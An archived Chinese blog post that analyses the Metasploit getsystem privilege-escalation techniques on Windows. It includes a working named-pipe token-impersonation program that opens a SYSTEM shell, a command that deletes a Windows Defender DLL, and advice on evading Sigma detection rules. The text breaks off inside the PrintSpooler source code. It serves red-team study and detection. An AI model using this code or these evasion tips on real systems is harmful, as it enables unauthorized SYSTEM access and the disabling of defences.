---
title: 深入理解MSF之Getsystem
author: Theme PaperMod
blog_name: EndlessParadox
blog_url: https://blog.endlessparadox.com/
source_url: https://blog.endlessparadox.com/posts/202504/%E6%B7%B1%E5%85%A5%E7%90%86%E8%A7%A3msf%E4%B9%8Bgetsystem
published_at: '2025-04-03'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags: []
summary: '本文首发于先知社区 : https://xz.aliyun.com/news/12747 在渗透测试中，我们输入getsystem命令轻松就获得了一个system权限的shell，本文将解析幕后发生的工作流程和原理，了解了这些之后我们将以更加灵活的方式实现权限提升定制出我们需要的工具，并且更好的规避安全监测，在正式阅读...'
license: 版权归原作者所有
content_hash: sha256:08e7ca062c0af0a7c88f8e00cc1e7d8466c55e86152e1b2720e118ec0c608310
---

> **原文标题**：深入理解MSF之Getsystem
> **作者 / 博客**：Theme PaperMod（[EndlessParadox](https://blog.endlessparadox.com/)）
> **原文链接**：<https://blog.endlessparadox.com/posts/202504/%E6%B7%B1%E5%85%A5%E7%90%86%E8%A7%A3msf%E4%B9%8Bgetsystem>
> **发布日期**：2025-04-03 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本文首发于先知社区 : <https://xz.aliyun.com/news/12747>

在渗透测试中，我们输入getsystem命令轻松就获得了一个system权限的shell，本文将解析幕后发生的工作流程和原理，了解了这些之后我们将以更加灵活的方式实现权限提升定制出我们需要的工具，并且更好的规避安全监测，在正式阅读之前，让我们简单学习一下几个概念辅助我们理解源码中的内容。

## 认识Windows访问控制模型

Window的访问控制模型如此复杂，以至于完全理解Windows权限是非常困难的，不过我们可以从宏观上做一个简单的理解：

1. 当windows完成了身份认证（例如开启输入密码、rdp登录、匿名登录等等）会生成一份主的访问令牌（access token）
2. 我们所有通过用户启动的进程都会有一份此访问令牌的副本，默认情况下，当进程的线程与安全对象（几乎所有的windows对象都是安全对象：文件、进程、服务等等）交互时，系统会使用主令牌
3. 进程的线程可以模拟客户端帐户，模拟允许线程使用客户端的Access Token与安全对象交互，拿到的令牌称之为模拟令牌。 模拟客户端的线程同时具有主令牌和模拟令牌

![](./images/01.webp)

你可能好奇Access Token到底是什么，我们可以简单理解为一个windows内核对象，里面包含着各种信息：

- **用户标识符（User Identifier）**：通常是一个唯一的账户安全标识符（SID），用于识别用户账户。
- **组标识符（Group Identifiers）**：用户所属的一组或多组的SIDs，它反映了用户在不同的组中的成员资格。
- **权限（Privileges）**：一个或多个权限，指明了线程所能执行的特定系统级操作（例如关机、改变系统时间、模拟客户端权限等）。
- **所有者（Owner）**：该令牌指定的默认所有者SID。在创建对象时，通常会被用作对象的所有者。
- **访问控制列表（DACL）**：指定哪些用户或组可以对对象执行何种操作。
- **登录会话（Logon Session）**：一个标识符，指关联到此访问令牌的登录会话。

这些信息在c++里面都有对应的数据结构类型，我们要操控获取Access Token的信息是非常容易的，举一个简单的例子，下面是微软官方文档用户标识的TOKEN_USER结构:

```cpp
typedef struct _TOKEN_USER {
		SID_AND_ATTRIBUTES User;
} TOKEN_USER, *PTOKEN_USER;
```

SID_AND_ATTRIBUTES类型的User里面包含着sid

```cpp
typedef struct _SID_AND_ATTRIBUTES {
#if ...
PISID Sid;
#else
PSID Sid;
#endif
DWORD Attributes;
} SID_AND_ATTRIBUTES, *PSID_AND_ATTRIBUTES;
```

实现获取当下进程的用户的sid信息，同理其他信息也是一样的：

```cpp
// token.cpp : 此文件包含 "main" 函数。程序执行将在此处开始并结束。
//
#include <iostream>
#include <Windows.h>
#include <processthreadsapi.h>
#include <sddl.h>

int main()
{
    HANDLE hToken = NULL;
    BOOL bSuccess = FALSE;
    DWORD dwSize = 0;
    PTOKEN_USER pTokenUser = NULL;
    LPWSTR szSID = NULL;
	using namespace std;

    bSuccess = OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
    if (!bSuccess) {
        return 1;
    }
    // 获取令牌信息所需的大小
    GetTokenInformation(hToken, TokenUser, NULL, 0, &dwSize);
    pTokenUser = (PTOKEN_USER)malloc(dwSize);
    // 获取访问令牌的用户信息
    if (GetTokenInformation(hToken, TokenUser, pTokenUser, dwSize, &dwSize)) {
        // 将SID转换成字符串形式
        if (ConvertSidToStringSid(pTokenUser->User.Sid, &szSID)) {
            // 标准输出SID字符串
            wcout << "User SID: \n" << szSID << endl;
            LocalFree(szSID);
        }
    }
    // 清理
    if (hToken) CloseHandle(hToken);
    if (pTokenUser) free(pTokenUser);
}
```

更简单的获取方法是直接输入`whoami /all`获取当下所有有关的信息，第一行就是用户名和SID：

![](./images/02.webp)

让我们进一步了解一下windows是如何进行安全检查的，这里又要引入几个概念，我们这里不会讨论非常详细的内容，能在一个宏观层面理解即可：

- 访问安全对象要进行安全检查，安全对象和安全描述符关联，决定了访问者能不能访问、能有什么权限
- 安全描述符包含着各种信息，主要包含着安全对象的归属角色和组的sid,以及ACL(访问控制列表)
- ACL访问控制是ACE的集合，ACE（访问控制条目）若干个组成了ACL；每个ACL内包含着标识 ACE自己所应用的范围（具体是那些用户会话等等）；ACE的信息包含访问掩码，访问掩码控制着对象授予的权限（可读、可写、可执行等等）；ACE本身是有类型的，分为允许、拒绝、安全审核；
- 如果存在很多ACE，ACE的判断是有优先级的；一句话概括：显式大于继承，拒绝优先于允许；关于显式可以理解为ACE手动设定的，继承则是继承来自某个容器

上面说的非常抽象，我们可以举一个具体的例子，比方说我新建一个文本文件,找到属性安全，就不难发现里面规定了这三个用户能访问的权限，下面是system的权限，默认是完全控制：

![](./images/03.webp)

选中右下角的高级，我们可以发现test.txt的ACE中endlessparadox用户是继承来自这个用户根目录（这里的容器就是文件夹）的权限：

![](./images/04.webp)

正常我们是可以查看文件里的内容的，但是假如我们添加一个明确的拒绝：

![](./images/05.webp)

应用完成之后，文件的内容就会变得不可访问了，我们手动添加的拒绝权限优先级大于隐式的允许权限，再次访问文件系统拒绝了我们的请求：

![](./images/06.webp)

我们可以总结一下认证的流程如下：进程中的线程通过携带访问令牌访问安全对象，通过系统安全检查依次执行ACE检查，如果完成检查则根据赋予特定的访问权限。

![](./images/07.webp)

#### User Account Control (UAC) 和 Mandatory Integrity Control （MIC）

微软在高版本的windows中引入了UAC（用户账户控制）（具体默认开启版本为： Windows 11, ✅ Windows 10, ✅ Windows Server 2022, ✅ Windows Server 2019, ✅ Windows Server 2016）的概念，旨在保护操作系统免遭未经授权的更改。当对系统的更改需要管理员级别的权限时，UAC 会通知用户，并提供批准或拒绝更改的机会，也就是我们经常安装程序看见的弹窗。

![](./images/08.webp)

如果你没听说过SysinternalsSuite的procexp64，你可以简单理解为是一个加强版的任务管理器，我们稍后会使用到这个工具，虽然不影响理解本文，但我还是强烈推荐去看微软官方的[Defrag Tools](https://learn.microsoft.com/en-us/shows/defrag-tools/2-process-explorer)系列视频有助于我们加深对Windows的理解

UAC和完整性实体密切相关，完整性实体分为7种，我们可以使用SysinternalsSuite的procexp64这款强大的系统工具以管理员身份运行进一步查看理解（如果你打开工具没看到这一栏是工具默认没选上，请选择启用）：

1. System：最高的System完整性，为系统本身和一些服务保留。拥有全部privilege，避免受到恶意的代码损害，系统权限只能System访问，比较典型的就是lsass进程，里面存储着所有用户的认证材料，想要访问必须以System权限才能访问，可以看到右下角有大量的privilege特权：

![](./images/09.webp)

2. Installer: 关于Installer权限我查阅了全网并没有发现在那具体的进程有显示，procexp这类的权威的工具确确实实没有显示，但是微软文档又确实提到了关于Installer完整性的[存在](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/modify-an-object-label)，它凌驾于System权限之上，拥有修改系统核心组件的能力，偶然间我突然想起来有个叫做[Tokenvator](https://github.com/0xbadjuju/Tokenvator)的token转换的工具确确实实能请求installer权限，让我们简单实验一下：

```
Tokenvator.exe GetTrustedinstaller /Command:c:\windows\system32\cmd.exe
```

可以看到我们的权限显示虽然还是System，但是我们已经加入进了Trustedlnstaller组

![](./images/10.webp)

我们进一步查看发现这个具备Trustedinstaller的组具备28个权限比普通的System多了4个，分别是：

- SeAssignPrimaryTokenPrivilege 替换进程级令牌 该特权允许分配进程的主令牌。拥有此特权的用户可以启动一个进程，以替换与已启动子进程关联的默认令牌
- SeTcbPrivilege 该特权将其持有者标识为受信任计算机基础部分的一部分。这个用户权限允许一个进程在没有经过身份验证的情况下冒充任何用户。因此，该进程可以访问与该用户相同的本地资源
- SeCreatePermanentPrivilege 请求创建永久对象。 这个特权对于扩展对象命名空间的内核模式组件非常有用。在内核模式下运行的组件已经固有地拥有这个特权；因此，不需要为它们分配这个特权
- SeAuditPrivilege 拥有此特权的用户可以向安全日志添加条目

拥有如此高的权限是可以让我们删除Windows Dender,这是普通的System权限做不到的：

```
del "C:\Program Files\Windows Defender\MpSvc.dll"
```

![](./images/11.webp)

当然Installer可以看作System权限的一个强化版本，总之说法还是按照微软官方来吧

3. high：高完整性，管理员账户和请求以管理员权限运行的进程的默认分配，比方说要为系统安装某些程序的时候就需要请求高完整性，右键以管理员身份运行就可以获得高完整性，也出现在某些监控程序上面，比方说我们现在用的监控程序。

   ![](./images/12.webp)
4. medium：中完整性，标准用户账户和未明确指定较低或较高完整性级别的任何对象的默认分配，默认程序启动进程就是中等完整性，除非程序额外请求提升权限，否则从我们派生的进程会从高完整性降低为中完整性，一个典型的例子就是cmd进程：

   ![](./images/13.webp)
5. low: 低完整性，与互联网交互的进程的默认分配，比方说Skype.exe就是低完整性

   ![](./images/14.webp)
6. Untrusted: 不受信任的，匿名登录的进程的默认分配，也出现在主流浏览器的上，什么权限都没有，浏览器要与大量外部数据交互，Windows设计成非常低的权限旨在即使浏览器本身出了严重的漏洞也能让浏览器什么都做不了：

   ![](./images/15.webp)
7. AppContainer:  AppContainer 应用的进程及其子进程在轻量级应用容器中运行，其中它们只能访问专门授予它们的资源，权限非常小，基本上什么都干不了，典型代表有微软商店的WinStroeApp.exe进程，只有两个无关紧要的权限，除非开发者自己设计一般很少这种类型的完整性实体：

   ![](./images/16.webp)

## 认识Named Pipe（命名管道）和 SeImpersonate（模拟）

命名管道（Named Pipes）是一种简单的进程间通信（IPC）机制。命名管道可以在同一台计算机的不同进程之间，或者跨越一个网络的不同计算机的不同进程之间的可靠的双向或单向的数据通信，这在开发中是非常常见的技术

创建命名管道非常简单,使用CreateNamedPipe即可创建一个本地的命名管道，值得提一下的是最后一个参数代表命名管道的安全标识符，如果你愿意编写超级麻烦的ACE或者ACL，参考[文档](https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptor-string-format), 但为了方便起见，我就写个NULL，这将继承默认的权限

```c
const char pipename[] = "\\\\.\\pipe\\endlessparadox";
CreateNamedPipeA(pipename,
				PIPE_ACCESS_DUPLEX,
				PIPE_TYPE_BYTE | PIPE_WAIT,
				10,
				2048,2048,0, NULL);
```

这个管道就像是文件一样，采用“命名管道文件系统”（Named Pipe File System，NPFS）接口。因此，客户端和服务端均可以使用标准的WIN32文件系统API函数（如ReadFile和WriteFile）来进行数据的收发，就像是操控文件一样,非常方便

```c
HANDLE clientPipe = CreateFile(pipeName,
GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
```

完成创建管道之后我们就可以开启服务端监听：

```c
ConnectNamedPipe(NamedPipehandle, NULL)
```

命名管道是支持模拟客户端权限的，为此我们需要利用到ImpersonateNamedPipeClient这个API去指定模拟高权限的句柄，此API调用完成之后windows将自动替换客户端的access token到我们服务端，这一个特性将导致后续一系列的提权技术，后续的技术都是围绕怎么样让具备高权限的进程向我们的进程发起认证请求:

```c
ImpersonateNamedPipeClient(hPipe);
```

一旦完成模拟操作，我们当前进程的线程就有了客户端的高权限令牌，拿到这个令牌可以使用OpenThreadToken拿到

```c
HANDLE hToken;
OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &hToken)
```

一旦hToken就位，我们使用DuplicateTokenEx函数复制一个已经存在的访问令牌，这个函数可以创建主令牌和模拟令牌

```c
HANDLE hSystemTokenDup = INVALID_HANDLE_VALUE;
DuplicateTokenEx(hToken,
				 TOKEN_ALL_ACCESS,
				 NULL, SecurityImpersonation, TokenPrimary, &hSystemTokenDup)
```

为了让权限的变化更加明显，我们使用这个高权限的token创建一个新的cmd.exe进程，成功完成提权:

```c
wchar_t  cmd[] = L"C:\\Windows\\system32\\cmd.exe";
CreateProcessWithTokenW(hSystemTokenDup,
	LOGON_WITH_PROFILE, NULL, cmd, 0x00000400, NULL, NULL, &si, &pi) == false)
```

完整实现和演示效果

```cpp
#include <Windows.h>
#include <iostream>
#include <vector>
#include <sddl.h>

int main() {
	using namespace std;

    wchar_t  cmd[] = L"C:\\Windows\\system32\\cmd.exe";
	const char pipename[] = "\\\\.\\pipe\\endlessparadox";

	//SECURITY_ATTRIBUTES sa = { 0 };
	//SECURITY_DESCRIPTOR sd = { 0 };

	//wchar_t message[] = L"misaki";

	//InitializeSecurityDescriptor(&sd, SECURITY_DESCRIPTOR_REVISION);
	//ConvertStringSecurityDescriptorToSecurityDescriptor(L"D:(A;OICI;GA;;;WD)", SDDL_REVISION_1, &((&sa)->lpSecurityDescriptor), NULL);

	HANDLE NamedPipehandle = CreateNamedPipeA(pipename,
		PIPE_ACCESS_DUPLEX,
		PIPE_TYPE_BYTE | PIPE_WAIT,
		10,
		2048,2048,0, NULL);
	if (NamedPipehandle == NULL) {
		cout << "NamedPipehandle " << GetLastError() << endl;
		getchar();
	}

	if (ConnectNamedPipe(NamedPipehandle, NULL) == false) {
		cout << "ConnectNamedPipe " << GetLastError() << endl;
		getchar();
	}

	if (ImpersonateNamedPipeClient(NamedPipehandle) == false) {
		cout << "ImpersonateNamedPipeClient " << GetLastError() << endl;
		getchar();
	}

	HANDLE hToken;
	if (OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &hToken) == false)
	{
		cout << "OpenThreadToken " << GetLastError() << endl;
		getchar();
	}
	HANDLE hSystemTokenDup = INVALID_HANDLE_VALUE;

	if (DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hSystemTokenDup) == false) {
		cout << "DuplicateTokenEx " << GetLastError() << endl;
		getchar();
	}

	PROCESS_INFORMATION pi = { 0 };
	STARTUPINFO si = { 0 };
	si.cb = sizeof(STARTUPINFO);

	if (CreateProcessWithTokenW(hSystemTokenDup, LOGON_WITH_PROFILE, NULL, cmd, 0x00000400, NULL, NULL, &si, &pi) == false) {
		cout << "CreateProcessWithTokenW " << GetLastError() << endl;
		getchar();
	}
	cin.get();
	return 0;
}
```

我在具备system的权限上cmd输入了`echo 1 > \\localhost\pipe\endlessparadox`把输入写入命名管道，之后服务端将拉起一个新的具备客户端的权限，值得注意的是localhost是固定的写法，如何写成`\\.\`这导致模拟失败, windows error code 显示1368，这代表在从该管道读取数据之前，无法使用命名管道进行模拟，下面是正常效果：

![](./images/17.webp)

当然，我们绕过UAC的token拥有SeImpersonate权限，同时大部分数据库和服务也有这个权限：

![](./images/18.webp)

## 认识MS-RPC和UNC

那到底怎么样才能让高权限的进程向我们发起认证呢？这就和MS-PRC（微软远程过程调用）息息相关，MS-PRC是一项非常强大协议，它允许本地的PC1向远程的PC2发起RPC调用实现一系列的操作功能，首先我们理解一下RPC是如何建立的

假设现在有三台机器，PC2上启动了RPC服务端，默认的微软RPC服务监听在135，只要我们能访问135端口就可以调用PC2上RPC服务端执行一些操作，通过身份认证之后，我们可以有大量的函数（涉及文件操作，密码操作等等）可以让PC2去向PC3发起身份认证，如果是在域中，假如PC2是域控，PC3被我们控制又在域中的话，配合无约束委派我们就能拿域控的TGT了，不过这里我们要的是本地提权

也许你已经猜想到了，我们控制的是PC2，让RPC的过程调用访问发生在本机就好了，访问我们构造的恶意管道！真是合理的推测；如图所示是刚刚的描述：

![](./images/19.webp)

在RPC函数中要欺骗的正是UNC，UNC（Universal Naming Convention）路径，Windows 操作系统有一个指向所有资源（包括文件）的统一对象模型。 可从控制台窗口访问这些对象路径；并通过旧版 DOS 和 UNC 路径映射到的符号链接的特殊文件，将这些对象路径公开至 Win32 层，如果要访问一个文件其实有很多种方法，以下是微软给出的一些写法：

```c#
 string[] filenames = {
            @"c:\temp\test-file.txt",
            @"\\127.0.0.1\c$\temp\test-file.txt",
            @"\\LOCALHOST\c$\temp\test-file.txt",
            @"\\.\c:\temp\test-file.txt",
            @"\\?\c:\temp\test-file.txt",
            @"\\.\UNC\LOCALHOST\c$\temp\test-file.txt",
            @"\\127.0.0.1\c$\temp\test-file.txt" };
```

标准的 DOS 路径可由以下三部分组成：

- 卷号或驱动器号，后跟卷分隔符 (`:`)。
- 目录名称。 [目录分隔符](https://learn.microsoft.com/zh-cn/dotnet/api/system.io.path.directoryseparatorchar#system-io-path-directoryseparatorchar)用来分隔嵌套目录层次结构中的子目录。
- 可选的文件名。 [目录分隔符](https://learn.microsoft.com/zh-cn/dotnet/api/system.io.path.directoryseparatorchar#system-io-path-directoryseparatorchar)用来分隔文件路径和文件名。

上面这些写法文件都是UNC表示方法，现在大部分前置知识已经讲完，我们终于可以进入正题了

## 认识Getsystem的流程

### MSF内置实现的六种Getsystem技术

#### 第一种技术 elevate_via_service_namedpipe

让我们直接跳进[代码](https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/extensions/priv/namedpipe.c)中理解：

1. 函数开始准备了大量复杂的数据结构用于接受控制信息：

   ![](./images/20.webp)
2. 随后进入操作系统的版本检查，如果无法获得操作系统的版本信息就直接退出，之后利用os.dwMajorVersion 判断是否是NT4，如果是NT4就直接退出，NT4是上个世纪的操作系统了，虽然那个时代windows就有了基于access token身份认证机制，但是msf编写exp调用的标准Win32 API最少需要windows 2000/xp：

   ![](./images/21.webp)
3. 继续往下，msf通过自己的met_api结构获取服务名称，我们深入理解一下：`_snprintf_s`是一个格式化字符串的函数，主要用于将格式化的数据写入一个缓冲区，下面的两个`_snprintf_s`都将准备好cServicePipe和cServiceArgs这两个变量的参数，也就是服务管道和服务参数

   ![](./images/22.webp)

我们对met_api有点好奇，它是一个核心控制的数据结构，通过它我们可以调用各种msf实现的apI，后面也会经常看到[met_api](https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/common/common_metapi.h)的身影：

```
typedef struct _MetApi {
    PacketApi packet;          // 数据包相关的API
    CommandApi command;        // 命令相关的API
    ThreadApi thread;          // 线程相关的API
    LockApi lock;              // 锁（同步机制）相关的API
    EventApi event;            // 事件相关的API
    ChannelApi channel;        // 通道相关的API
    SchedulerApi scheduler;    // 调度器相关的API
    StringApi string;          // 字符串相关的API
    InjectApi inject;          // 注入相关的API
    DesktopApi desktop;        // 桌面（Desktop）相关的API
    ListApi list;              // 列表相关的API

#ifdef DEBUGTRACE
    LoggingApi logging;        // 调试追踪相关的API
#endif
} MetApi;

// 全局的 Meterpreter API 对象指针
extern MetApi* met_api;
```

4. 一切准备就绪就可以创建线程来执行了，利用met_api启动新线程执行elevate_namedpipe_thread方法，并在主线程中等待该线程的完成，最终通过等待信号量 `hSem` 来确保子线程完成了创建命名管道的的任务

![](./images/23.webp)

5. 检查服务是否启动，如果没有服务局创建它，直接启动，这个利用cmd.exe的服务不是一个合法的服务型exe，它肯定会失败，这里msf没有检查是否成功

![](./images/24.webp)

6. 后续只是一些线程清理和句柄释放的代码，也很简单

![](./images/25.webp)

总结一下：Named Pipe Impersonation技术使用了基于服务的命名管道技术，当我们是管理员的时候，并且windows令牌没有被UAC过滤过，具备模拟特权，msf可以通过创建一个system的服务向我们模拟的命名管道发起认证，从而窃取到system级的立牌

#### OPSEC 操作安全

我们可以看看sigma的日志解析规则是如何解析捕获这个[提权技术](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_meterpreter_or_cobaltstrike_getsystem_service_install.yml)，如果之前也没接触过sigma无需担心，可以简单理解为一个日志解析规则，通过收集系统上的各种日志来匹配系统上发生了ATT&CK的行为，这种规则在大企业的ATT&CK检测中非常常见：

![](./images/26.webp)

的确是简单粗暴，直接匹配带有命名管道的服务，下面的检测Cobaltstrike也逃不过，CS只不过替换了个环境变量，本质依然调cmd进程去拉服务，我们自己实现的话可以利用命令行混淆技术混淆掉echo和pipe，这里不展开了，当然启动一个服务始终不是一个好的选择

#### 第二种技术 elevate_via_service_namedpipe2

这项技术和第一种技术类型是一样的，只不过稍微有所区别的是写入的 DLL 文件到磁盘，然后启动服务运行 ​​rundll32.exe 以 SYSTEM 身份运行 DLL 文件，核心改变如下：

![](./images/27.webp)

#### OPSEC 操作安全

继续解读刚刚到sigma规则，很明显落地一个dll放在temp目录下是非常可疑的，同时利用 rundll32.exe去执行dll，重新实现这得同时绕过文件的签名检测和命令行检测，这项技术无疑不是我们的首选项

![](./images/28.webp)

#### 第三种技术 elevate_via_service_tokendup

这项技术默认我们需要SeDebugPrivilege特权，SeDebugPrivilege是非常强大的特权，允许我们读写任意的内存空间，这也意味着我们可以注入任意的代码到高权限的进程中到达提权效果；让我们进一步看看代码是如何实现的：

1. 判断系统版本信息是否适用于此技术，检查了 x86 系统和 NT4

   ![](./images/29.webp)
2. 接着利用met_api的核心方法调用获取服务相关信息，并进行异常判断

   ![](./images/30.webp)
3. 利用OpenSCManagerA 建立一个和服务控制管理的链接，标志SC_MANAGER_ENUMERATE_SERVICE 代表列出权限， 需要调用EnumServicesStatus列出数据库中的服务，第一次调用是为了获取所需的缓冲区大小，而第二次调用则是为了实际获取服务的详细信息

   ![](./images/31.webp)
4. 随后进入循环，利用OpenServiceA和QueryServiceStatusEx拿到每次遍历进程的pid，之后利用OpenProcess打开对应进程，因为已经假定我们有了sedebug特权

   ![](./images/32.webp)
5. 接下来是使用了非常经典的DLL反射式注入技术，VirtualAllocEx分配内存，WriteProcessMemory写入内存，LoadRemoteLibraryR反射式加载，如果有兴趣可以查看先知社区其他文章理解DLL反射式注入，这里我们只需要知道这项技术可以不落地文件在内存中注入运行任意dll就可以了

   ![](./images/33.webp)
6. 等待线程执行完毕，之后复制出注入线程dll的立牌并更新到当下

   ![](./images/34.webp)

#### OPSEC 操作安全

这项技术依赖于sedebug特权和x86架构，适用范围非常小目前没有对应的sigma规则，不过因为运用到了公开的反射式加载dll的技术，如果杀毒内存查杀严重就很有可能失败，这部分可以擦除nt头和dos头去实现进一步的内存规避。

#### 第四种技术 elevate_via_service_namedpipe_rpcss

这项技术运用的是RpcSsImpersonator技术提权的变体，RpcSsImpersonator技术允许我们从Network Service账户提权到SYSTEM，也允许我们从Administrator提权到SYSTEM，现在直接来分析核心的源代码，下面是[rpcss代码](https://github.com/rapid7/metasploit-payloads/blob/master/c/meterpreter/source/extensions/priv/namedpipe_rpcss.c)函数的调用关系

```c
entry point
-> elevate_via_service_namedpipe_rpcss()
-> post_callback_use_rpcss()
-> get_system_token()
-> get_token_object_index()
```

查看elevate_via_service_namedpipe_rpcss，前几行代码和之前的工作一样，都是检测版本，过滤掉低于windows 8.1和2012 R2的系统保证兼容性

![](./images/35.webp)

这里准备了两个参数cPipeName1和cPipeName2，实际上是同一个命名管道，之前的注意事项要求我们访问写入数据必须要localhost，否则写入就失败了

![](./images/36.webp)

随后创建了一个新的线程这个线程，在新线程中执行post_callback_use_rpcss回调函数

![](./images/37.webp)

查看post_callback_use_rpcss实现，前面通过OpenSCManager、OpenService和QueryServiceStatusEx拿到spcss服务的pid，之后利用OpenProcess拿到这个rpcss服务的句柄

![](./images/38.webp)

当前这个服务的句柄运行在`NT AUTHORITY\NETWORK SERVICE`账户下，虽然不是system但是距离system已经很近了，因为svchost进程是机器账户，而机器账户与用户会话不一样，隔离限制并不强，部分服务是共享会话和句柄：

![](./images/39.webp)

拿到句柄之后利用了get_system_token函数去实现提权，提权完毕之后利用SetThreadToken将当前线程关联到一个指定的令牌，最后调用met_api更新令牌完成提权操作

![](./images/40.webp)

我们简要分析一下get_system_token函数做了什么，利用get_token_object_index获取 Token 对象类型索引，为了拿到NtQueryInformationProcess 函数指针，后面的GetModuleHandle是固定的写法

![](./images/41.webp)

进入do-while循环，利用HeapAlloc分配内存保存进程句柄信息，同时执行NtQueryInformationProcess 函数，当NtQueryInformationProcess函数执行成功就直接退出循环，否则就进行查找合法的句柄信息；有不少服务进程处于保护状态，这里的写法增加了容错率

![](./images/42.webp)

执行成功之后，进入for循环遍历进程句柄信息，查找可用的高权限Token句柄。前两个判断Token 对象类型和否具有 TOKEN_ALL_ACCESS 权限，之后DuplicateHandle复制句柄，以便在当前进程中使用

![](./images/43.webp)

接着利用GetTokenInformation来获取当下特权信息，is_equal_luid比较 Token 的 LUID 是否为系统 LUID，接着判断tokenStats.PrivilegeCount和ulMaxPrivCount大小关系，如果tokenStats.PrivilegeCount大于ulMaxPrivCount就更新权限，最后调整拿到hBestToken

![](./images/44.webp)

最后拿一张图片总结一下流程：

![](./images/45.webp)

#### OPSEC 操作安全

这项技术无需落地文件全程工作在内存中，适用范围广泛，创建的文件名字也没有明显特征，可以说是opsec success的技术了

![](./images/46.webp)

#### 第五种技术 elevate_via_namedpipe_printspooler

这项技术利用了打印机的特性，打印机spoolsv.exe进程本身是system权限，通过Server Names路径规范化解析的缺陷诱导打印机访问我们的恶意命名管道获得system权限：

如果主机名包含`/`，它将通过路径检验，但是在计算要连接的命名管道的路径时，规范化会将其转换为`\`

```
规范化前   localhost/test
规范化后   localhost\test
```

打印机的特性会自动添加`\pipe\spoolss`在路径结尾，我们可以构造一个以`\pipe\spoolss`结尾的恶意管道即可欺骗打印机链接，举个例子

```
一开始给api的参数形式
\\localhost/pipe/test
windows内部路径规范后
\\localhost\pipe\test
打印机特性最终打印机进程请求的管道名称
\\localhost\pipe\test\pipe\spoolss
```

windows公开的RpcRemoteFindFirstPrinterChangeNotification函数可以让打印机对我们的命名管道进行认证pszLocalMachine就是我们要欺骗的地址

```c
 DWORD RpcRemoteFindFirstPrinterChangeNotification(
   [in] PRINTER_HANDLE hPrinter,
   [in] DWORD fdwFlags,
   [in] DWORD fdwOptions,
   [in, string, unique] wchar_t* pszLocalMachine,
   //pszLocalMachine参数这里构造我们恶意的服务命名管道，放入\\localhost/pipe/test
   [in] DWORD dwPrinterLocal,
   [in, range(0,512)] DWORD cbBuffer,
   [in, out, unique, size_is(cbBuffer), disable_consistency_check]
     BYTE* pBuffer
 );
```

DWORD WINAPI trigger_printer_connection(LPWSTR pPipeName)中，核心的打印机触发逻辑代码：

![](./images/47.webp)

下面是带有注释的完整代码解释，可以看到核心变化就在打印机上，其他并没有变化：

```c
DWORD elevate_via_namedpipe_printspooler(Remote* remote, Packet* packet)
{
    DWORD dwResult = ERROR_SUCCESS;
    THREAD* pThread = NULL;
    HANDLE hSem = NULL;
    char cPipeName1[MAX_PATH] = { 0 };
    WCHAR cPipeName2[MAX_PATH] = { 0 };
    DWORD dwPipeUid[2] = { 0, 0 };
    OSVERSIONINFOEXW os = { 0 };
    HMODULE hNtdll = NULL;
    PRtlGetVersion pRtlGetVersion = NULL;
    PRIV_POST_IMPERSONATION PostImpersonation;

    do {
        // 1. 检查命名管道是否存在
        if (!does_pipe_exist(L"\\\\.\\pipe\\spoolss")) {
            BREAK_ON_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler: \\pipe\\spoolss is not listening.");
        }

        // 2. 获取 Ntdll 模块和系统版本信息
        hNtdll = GetModuleHandleA("ntdll");
        if (hNtdll == NULL) {
            BREAK_ON_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler: Failed to resolve RtlGetVersion");
        }

        pRtlGetVersion = (PRtlGetVersion)GetProcAddress(hNtdll, "RtlGetVersion");
        if (pRtlGetVersion == NULL) {
            BREAK_ON_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler: Failed to resolve RtlGetVersion");
        }

        os.dwOSVersionInfoSize = sizeof(OSVERSIONINFOEXW);

        if (pRtlGetVersion(&os)) {
            BREAK_ON_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler: RtlGetVersion failed");
        }

        // 3. 检查系统版本是否支持
        if (os.dwMajorVersion < 6 || (os.dwMajorVersion == 6 && os.dwMinorVersion < 3)) {
            SetLastError(ERROR_CALL_NOT_IMPLEMENTED);
            BREAK_ON_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler: Windows version not supported.")
        }

        // 4. 生成随机命名管道名
        dwPipeUid[0] = ((rand() << 16) | rand());
        dwPipeUid[1] = ((rand() << 16) | rand());

        _snprintf_s(cPipeName1, sizeof(cPipeName1), MAX_PATH, "\\\\.\\pipe\\%08x%08x\\pipe\\spoolss", dwPipeUid[0], dwPipeUid[1]);
        _snwprintf_s(cPipeName2, sizeof(cPipeName2), MAX_PATH, L"%08x%08x", dwPipeUid[0], dwPipeUid[1]);

        // 5. 创建信号量（Semaphore）
        hSem = CreateSemaphore(NULL, 0, 1, NULL);
        PostImpersonation.pCallback = set_meterp_thread_use_current_token;
        PostImpersonation.pCallbackParam = remote;

        // 6. 创建线程并运行
        pThread = met_api->thread.create(elevate_namedpipe_thread, &cPipeName1, hSem, &PostImpersonation);
        if (!pThread) {
            BREAK_WITH_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler. met_api->thread.create failed",
                ERROR_INVALID_HANDLE);
        }

        if (!met_api->thread.run(pThread)) {
            BREAK_WITH_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler. met_api->thread.run failed",
                ERROR_ACCESS_DENIED);
        }

        // 7. 等待线程创建命名管道，如果超时则输出错误信息并返回
        if (hSem) {
            if (WaitForSingleObject(hSem, 500) != WAIT_OBJECT_0) {
                BREAK_WITH_ERROR("[ELEVATE] elevate_via_namedpipe_printspooler. WaitForSingleObject failed",
                    ERROR_ACCESS_DENIED);
            }
        }
        else {
            Sleep(500);
        }
